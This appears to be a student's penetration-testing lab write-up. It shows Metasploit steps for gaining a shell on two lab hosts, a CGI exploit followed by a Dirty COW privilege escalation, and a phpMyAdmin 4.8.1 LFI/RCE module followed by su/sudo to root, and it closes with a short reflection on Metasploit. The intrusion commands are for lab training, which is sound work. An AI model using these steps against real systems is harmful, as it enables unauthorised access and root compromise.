# Revisiting Cupcake

## Step-by-Step

**Start metasploit:** `msfconsole`

**Set Exploit:** `use exploit/path/to/exploit`

**Show available options:** `options`

**You must set RHOSTS:** `set RHOSTS 10.0.5.23`

**Set TARGETURI** (this is how you want to exploit): `set TARGETURI /cgi-bin/status`

**Set your local port:** `set LPORT 443`

**Now exploit 😈:** `exploit` 

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/772f9985-2abe-47b8-8577-abbdf04a185d" />

- Open shell: `shell`

**IF YOU CANNOT SEE THE SHELL RUN THIS COMMAND:** `python -c 'import pty; pty.spawn("/bin/bash")'`

Run `uname -a` to see what Linux kernel version is running.

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/2328e34a-55d6-4714-8a2e-8149376f17a7" />

Now we can find the exploit to use:

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/158d4622-3564-45b2-8311-31b3525ceb30" />

Now upload the file within metasploit:

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/7a840d37-1a01-4c49-adcb-d401ebe998d5" />

Now enter back into `shell` and `cd /tmp` and you should see the dirty.c file (unless you change the name which I highly recommend).

Run the commands below to setup the exploit:

- It will ask you to create a new password for the account.
<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/28f69630-cee6-4891-8f43-5a5aed14870f" />

- Once you ran the commands you can `su firefart` (the new account it created) and you should have root priveleges.
<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/d68d5430-dd51-4fc8-94f7-a33017aa799e" />
<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/7340006b-c0b0-4a1e-ace8-f868a9d3c46a" />

# Another Target: Nancurinir

## Step-by-Step

- First I found what ports were open:
<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/1ac58fa9-670f-45e1-bc05-9dc6afa32fa1" />

Then `curl http://10.0.5.28/phpmyadmin/`

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/dfb08ae1-482e-4059-8ce2-5c6debd844f7" />

We can see it's using phpmyadmin version 4.8.1

Now we can find the exploit for that. https://www.exploit-db.com/exploits/50457

```
msfconsole

search phpmyadmin

use exploit/multi/http/phpmyadmin_lfi_rce
```
<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/940479af-d2dd-4095-9292-908e6151a589" />

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/0f369953-999b-4d12-84ea-b996a91c77d1" />


set PASSWORD gandalfthewhite

set RHOSTS 10.0.5.28

exploit


<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/8ba02f50-002c-412a-b3ba-7e0e1ab8e074" />

Enter shell with `shell` (you will have to run `python3 -c 'import pty; pty.spawn("/bin/bash")')

Switch user to gandalf: `su gandalf`  
Password: gandalfthewhite

Now switch to root with `sudo su root` and enter gandalf password

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/cafe1dd0-ea3d-42a7-82a8-26f3d42a220d" />

## Deliverable 3
Metasploit is much easier to use. It takes time to learn everything you need for operating Metasploit but once you do it's a game changer. Metasploit may take more effort than a hand crafted exploit and cannot work in all cases but overall it makes exploiting easier. It feels more as it has a more streamlined process the process of learning metasploit was also overall more enjoyable because I found it easier to wrap my head around.